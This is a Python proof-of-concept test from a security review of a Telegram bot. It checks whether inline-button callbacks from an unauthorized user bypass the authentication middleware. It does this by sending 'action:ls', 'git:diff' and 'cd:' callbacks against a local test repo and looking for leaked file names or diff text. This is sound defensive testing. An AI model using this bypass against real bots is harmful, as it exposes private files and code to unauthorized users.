"""F-01: inline-button callbacks bypassed auth/security/rate-limit middleware.

Original PoC (runtime review sec. 3 F-01): an unauthorized user (id 999) pressed
``action:ls`` / ``git:diff`` (classic mode) and ``cd:`` (agentic mode) and
received directory listings and uncommitted diffs.

Here the real middleware + handlers process real PTB ``Update`` objects.
VULNERABLE if any callback from the unauthorized user produces content from the
approved directory (file names / diff text) or switches the user's directory.
Control: the allowed user must still be able to use the same buttons.
"""

import asyncio
import subprocess

from _bot_harness import ATTACKER, OWNER, build_bot, build_settings, callback_update
from _common import tmpdir, verdict

SECRET_LINE = "CONFIDENTIAL-CHANGE-LINE"


def make_repo():
    root = tmpdir("poc-f01-")
    (root / "projA").mkdir()
    (root / "README.md").write_text("hello\n")
    git = ["git", "-c", "user.email=a@b.c", "-c", "user.name=poc"]
    subprocess.run(["git", "init", "-q"], cwd=root, check=True)
    subprocess.run([*git, "add", "."], cwd=root, check=True)
    subprocess.run([*git, "commit", "-qm", "init"], cwd=root, check=True)
    (root / "README.md").write_text(f"hello\n{SECRET_LINE}\n")
    return root


async def press(app, user_id, data, n):
    await app.process_update(callback_update(app, user_id, data, update_id=n))


async def run_mode(agentic: bool):
    root = make_repo()
    bot, app, sent = await build_bot(build_settings(root, agentic))
    cases = ["cd:projA"] if agentic else ["action:ls", "git:diff", "cd:projA"]
    leaks, control_ok = [], []
    for i, data in enumerate(cases, start=1):
        sent.clear()
        await press(app, ATTACKER, data, i)
        out = " | ".join(sent)
        if any(m in out for m in (SECRET_LINE, "README.md", "projA", "Switched")):
            leaks.append(
                f"{'agentic' if agentic else 'classic'} {data!r} -> {out[:90]!r}"
            )
    for i, data in enumerate(cases, start=50):  # control: authorized user
        sent.clear()
        await press(app, OWNER, data, i)
        out = " | ".join(sent)
        control_ok.append(bool(out))
    await app.shutdown()
    return leaks, all(control_ok)


async def main():
    leaks, ctl = [], []
    for agentic in (False, True):
        l, ok = await run_mode(agentic)
        leaks += l
        ctl.append(ok)
    print(f"control (authorized user gets responses in both modes): {all(ctl)}")
    verdict(bool(leaks), f"{len(leaks)} unauthorized callback(s) served", leaks)


asyncio.run(main())
